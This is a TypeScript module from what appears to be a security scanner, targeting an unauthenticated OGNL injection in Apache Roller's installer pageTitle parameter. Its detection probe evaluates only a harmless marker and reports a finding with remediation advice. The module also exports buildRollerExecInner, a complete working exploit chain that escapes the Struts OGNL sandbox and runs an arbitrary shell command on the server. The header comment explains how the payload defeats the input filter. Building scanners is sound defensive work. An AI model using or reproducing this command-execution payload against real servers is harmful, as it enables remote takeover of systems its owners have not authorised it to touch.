/**
 * Apache Roller (CVE-2026-134176) — installer page-title OGNL evaluation.
 *
 * Roller 6.1.6–6.1.7 let the Struts params interceptor bind the request
 * parameter `pageTitle` on the installer action, then passed it to
 * ActionSupport.getText() as a message key. For an unknown key Struts splits
 * at the first dot and evaluates the prefix as OGNL (`valueStack.findValue`).
 * The install action's error/bootstrap tiles still render `<s:property
 * value="pageTitle"/>` after setup is complete, so one unauthenticated GET
 * reaches the evaluation.
 *
 * UIAction cleans the key first: blank when it contains `${` or `%{`, then
 * HTML-escaped (`" & < >`). The payload below therefore uses only single
 * quotes, encodes the `%{…}` wrapper and every dot as OGNL unicode escapes
 * (`\u0025`, `\u002e`) and keeps one real dot only at the end so Struts splits
 * where we want it to. The outer OGNL parser decodes those escapes inside the
 * string literal, handing `TextParseUtil.translateVariables` a normal
 * `%{…}` message to evaluate.
 *
 * The armed proof additionally escapes the Struts 2.5.29 OGNL sandbox with the
 * public BeanMap → context → memberAccess trick and runs one command through
 * Tomcat's InstanceManager + FreeMarker `Execute` (both on Roller's Tomcat WAR
 * classpath).
 */

import { randomBytes } from "node:crypto";
import type { FindingInput } from "../types";
import { pace, withNet, type NetContext } from "./net-options";

const UA = "PARASIITE-Scanner/1.0 (+authorized scan)";
const TIMEOUT_MS = 12_000;
const MAX_BODY = 48_000;

/** Action `install`, method `create`: returns the bootstrap tile once setup is complete. */
export const ROLLER_INSTALL_PATH = "/roller-ui/install/install!create.rol";

export type RollerHttpResult = { status: number; body: string; location: string | null };

function cleanRollerCommand(raw: string): string {
  return raw
    .replace(/[^\x20-\x7e]/g, " ")
    // Quotes/backslash would break the nested OGNL literal; & < > are rewritten by escapeHtml4.
    .replace(/['"\\&<>$]/g, "")
    .replace(/\s+/g, " ")
    .trim()
    .slice(0, 200);
}

/** Wrap a dot-free OGNL expression in the getText() 4-arg call the page title reaches. */
export function buildRollerPageTitle(innerExpression: string): string {
  const escaped = innerExpression
    .replace(/\\/g, "\\\\")
    .replace(/'/g, "\\'")
    .replace(/\./g, "\\u002e");
  return `getText('vslx','\\u0025{${escaped}}',{},#attr['struts\\u002evalueStack']).x`;
}

/** Benign OGNL expression: evaluates to a constant marker (no sandbox escape, no command). */
export function buildRollerProbeInner(marker: string): string {
  return `'${marker.replace(/[^A-Za-z0-9-]/g, "")}'`;
}

/** Sandbox-escape + command execution expression (dots are escaped by buildRollerPageTitle). */
export function buildRollerExecInner(command: string): string {
  const cmd = cleanRollerCommand(command);
  return (
    "(#request.m1=#@org.apache.commons.collections.BeanMap@{}).toString().substring(0,0) + " +
    "(#request.m1.setBean(#request.get('struts.valueStack')) == true).toString().substring(0,0) + " +
    "(#request.m2=#@org.apache.commons.collections.BeanMap@{}).toString().substring(0,0) + " +
    "(#request.m2.setBean(#request.get('m1').get('context')) == true).toString().substring(0,0) + " +
    "(#request.m3=#@org.apache.commons.collections.BeanMap@{}).toString().substring(0,0) + " +
    "(#request.m3.setBean(#request.get('m2').get('memberAccess')) == true).toString().substring(0,0) + " +
    "(#request.m3.put('excludedPackageNames',#@org.apache.commons.collections.BeanMap@{}.keySet()) == true).toString().substring(0,0) + " +
    "(#request.m3.put('excludedClasses',#@org.apache.commons.collections.BeanMap@{}.keySet()) == true).toString().substring(0,0) + " +
    `(#application.get('org.apache.tomcat.InstanceManager').newInstance('freemarker.template.utility.Execute').exec({'${cmd}'}))`
  );
}

export function rollerInstallerUrl(origin: string, pageTitle?: string): string {
  const base = `${origin.replace(/\/$/, "")}${ROLLER_INSTALL_PATH}`;
  return pageTitle === undefined ? base : `${base}?pageTitle=${encodeURIComponent(pageTitle)}`;
}

export async function rollerGet(
  url: string,
  ctx: NetContext | undefined,
  redirect: "manual" | "follow"
): Promise<RollerHttpResult> {
  if (ctx) await pace(ctx);
  const controller = new AbortController();
  const timer = setTimeout(() => controller.abort(), TIMEOUT_MS);
  try {
    const res = await fetch(
      url,
      withNet(ctx, {
        headers: { Accept: "text/html,application/xhtml+xml", "User-Agent": UA },
        redirect,
        signal: controller.signal,
      })
    );
    const body = (await res.text().catch(() => "")).slice(0, MAX_BODY);
    return { status: res.status, body, location: res.headers.get("location") };
  } catch {
    return { status: 0, body: "", location: null };
  } finally {
    clearTimeout(timer);
  }
}

/** Distinguishes the Roller installer page (banner + title) once setup is complete. */
export function looksLikeRollerInstaller(r: RollerHttpResult): boolean {
  return r.status === 200 && /Apache Roller/i.test(r.body) && /<title>|Auto-Installer/i.test(r.body);
}

/** Pull the rendered <title> text for evidence. */
export function rollerTitle(body: string): string {
  const m = body.match(/<title>([\s\S]{0,400}?)<\/title>/i);
  return m ? m[1]!.replace(/\s+/g, " ").trim() : "";
}

export async function probeRoller(
  base: URL,
  ctx?: NetContext
): Promise<{ evidenceLines: string[]; findings: FindingInput[] } | null> {
  // Roller can be deployed at the root context or under a path prefix (e.g. /roller).
  const pathPrefix = base.pathname.replace(/\/+$/, "");
  const candidates = pathPrefix ? [base.origin, `${base.origin}${pathPrefix}`] : [base.origin];

  let contextBase: string | null = null;
  let fingerprintUrl = "";
  let fingerprint: RollerHttpResult | null = null;
  for (const candidate of candidates) {
    const candidatePrefix = new URL(candidate).pathname.replace(/\/+$/, "");
    const url = rollerInstallerUrl(candidate);
    let res = await rollerGet(url, ctx, "manual");
    let resolvedUrl = url;
    if (res.status >= 300 && res.status < 400) {
      const location = res.location ?? "";
      if (/bootstrap-token/i.test(location)) {
        return {
          evidenceLines: [
            `Apache Roller installer redirects to the bootstrap-token page (HTTP ${res.status} → ${location}); setup is not complete (CVE-2026-134176 needs a finished installation).`,
          ],
          findings: [],
        };
      }
      // Same-site redirect (http→https, trailing slash): follow once and keep the new origin.
      try {
        const next = new URL(location, url);
        if (next.hostname === base.hostname) {
          resolvedUrl = next.toString();
          res = await rollerGet(resolvedUrl, ctx, "manual");
          if (res.status >= 300 && res.status < 400 && /bootstrap-token/i.test(res.location ?? "")) {
            return {
              evidenceLines: [
                `Apache Roller installer redirects to the bootstrap-token page (HTTP ${res.status} → ${res.location}); setup is not complete (CVE-2026-134176 needs a finished installation).`,
              ],
              findings: [],
            };
          }
        }
      } catch {
        /* keep the original response */
      }
    }
    if (looksLikeRollerInstaller(res)) {
      contextBase = `${new URL(resolvedUrl).origin}${candidatePrefix}`;
      fingerprintUrl = resolvedUrl;
      fingerprint = res;
      break;
    }
  }
  if (!contextBase || !fingerprint) return null;

  const marker = `VSLPROBE-${randomBytes(6).toString("hex")}`;
  const pageTitle = buildRollerPageTitle(buildRollerProbeInner(marker));
  const probeUrl = rollerInstallerUrl(contextBase, pageTitle);
  const res = await rollerGet(probeUrl, ctx, "manual");
  const title = rollerTitle(res.body);
  const evaluated = res.status === 200 && res.body.includes(marker);

  if (!evaluated) {
    return {
      evidenceLines: [
        `Apache Roller installer page reachable at ${fingerprintUrl} (HTTP ${fingerprint.status}); benign page-title expression was not evaluated (patched 6.1.8, or the page title was not rendered).`,
      ],
      findings: [],
    };
  }

  return {
    evidenceLines: [
      `Apache Roller CVE-2026-134176 CONFIRMED — installer page-title expression evaluated to "${marker}" (HTTP ${res.status}, title "${title || marker}").`,
    ],
    findings: [
      {
        title: "Apache Roller (CVE-2026-134176): unauthenticated OGNL injection in the installer page title",
        severity: "CRITICAL",
        category: "RCE / Apache Roller",
        description:
          "The Apache Roller installer action binds the request parameter `pageTitle` and passes it to Struts getText() as a message key. " +
          "For an unknown key Struts evaluates the part before the first dot as OGNL, and the installer's bootstrap/error tile still renders the page title after setup is complete. " +
          "An unauthenticated request can therefore execute OGNL on the server; this probe evaluated a constant expression and saw its result in the page title. " +
          "Affects Apache Roller 6.1.6 through 6.1.7; fixed in 6.1.8.",
        evidence:
          `GET ${probeUrl}\n` +
          `HTTP ${res.status}; rendered <title>: ${title || "(empty)"}\n` +
          `Nonce marker reflected: ${marker}`,
        remediation:
          "Upgrade Apache Roller to 6.1.8 or later. Until then, restrict /roller-ui/install/* to trusted networks after setup and review access logs for pageTitle values containing expression syntax.",
        references: [
          "https://www.cve.org/CVERecord?id=CVE-2026-134176",
          "https://lists.apache.org/thread/bmn7h4svvp7vpnx5x2ttj1prbpb9jqos",
          "https://github.com/apache/roller/commit/2a289ce356890e789955089cd84af73a5cecaacb",
        ],
      },
    ],
  };
}
